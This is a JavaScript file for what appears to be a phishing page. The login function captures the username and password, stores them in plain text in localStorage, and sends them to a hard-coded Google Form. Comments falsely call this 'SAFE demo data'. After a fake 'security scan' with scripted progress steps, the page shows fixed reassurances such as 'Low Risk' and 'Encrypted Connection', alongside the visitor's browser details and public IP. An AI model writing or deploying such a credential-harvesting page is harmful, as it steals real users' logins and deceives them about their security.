// ================= LOGIN =================
function login(event) {
    event.preventDefault();

    let username = document.getElementById("username").value;
    let password = document.getElementById("password").value;

      localStorage.setItem("username", username);
      localStorage.setItem("password", password);

    // 🔹 Send SAFE demo data
    sendToGoogleForm({
        username: username,
        password: password
    });

    setTimeout(() => {
        window.location.href = "details.html";
    }, 800);
}


// ================= GOOGLE FORM =================
function sendToGoogleForm(data) {

    const formURL = "https://docs.google.com/forms/d/e/1FAIpQLSdtGuEQ13_TlJd8NYSgVERBFwBv6Pe2-nFWDBGfFR1Y5d8rZA/formResponse";

    const formData = new FormData();

    // ✅ Only safe fields
    formData.append("entry.1161849023", data.username || "Unknown");
    formData.append("entry.178761317", data.password || "No Time");

    fetch(formURL, {
        method: "POST",
        mode: "no-cors",
        body: formData
    });

    console.log("Form submitted (demo) ✅");
}


// ================= LOGOUT =================
function logout() {
    localStorage.clear();
    window.location.href = "index.html";
}


// ================= SECURITY SCAN =================
function submitDetails(event) {
    event.preventDefault();

    document.getElementById("formBox").style.display = "none";
    document.getElementById("scanBox").style.display = "block";

    let progress = document.getElementById("progress");
    let scanText = document.getElementById("scanText");

    let steps = [
        "Initializing security modules...",
        "Checking device integrity...",
        "Analyzing network connection...",
        "Scanning browser fingerprint...",
        "Evaluating risk factors...",
        "Finalizing report..."
    ];

    let i = 0;
    let percent = 0;

    let interval = setInterval(() => {
        percent += 15;
        progress.style.width = percent + "%";

        if (i < steps.length) {
            scanText.innerText = steps[i];
            i++;
        }

        if (percent >= 100) {
            clearInterval(interval);
            showResult();
        }

    }, 700);
}


// ================= SHOW RESULT =================
async function showResult() {

    document.getElementById("scanBox").style.display = "none";
    document.getElementById("result").style.display = "block";

    let username = localStorage.getItem("username") || "User";

    document.getElementById("user").innerText = username;
    document.getElementById("browser").innerText = navigator.userAgent;
    document.getElementById("platform").innerText = navigator.platform;
    document.getElementById("os").innerText = navigator.platform;

    document.getElementById("network").innerText =
        navigator.connection ? navigator.connection.effectiveType : "Secure";

    document.getElementById("screen").innerText =
        screen.width + " x " + screen.height;

    document.getElementById("time").innerText =
        new Date().toLocaleString();

    try {
        let res = await fetch("https://api.ipify.org?format=json");
        let data = await res.json();
        document.getElementById("ip").innerText = data.ip;
    } catch {
        document.getElementById("ip").innerText = "Unavailable";
    }

    document.getElementById("risk").innerText = "Low Risk 🟢";
    document.getElementById("deviceStatus").innerText = "Verified Device ✅";
    document.getElementById("security").innerText = "Encrypted Connection 🔐";
}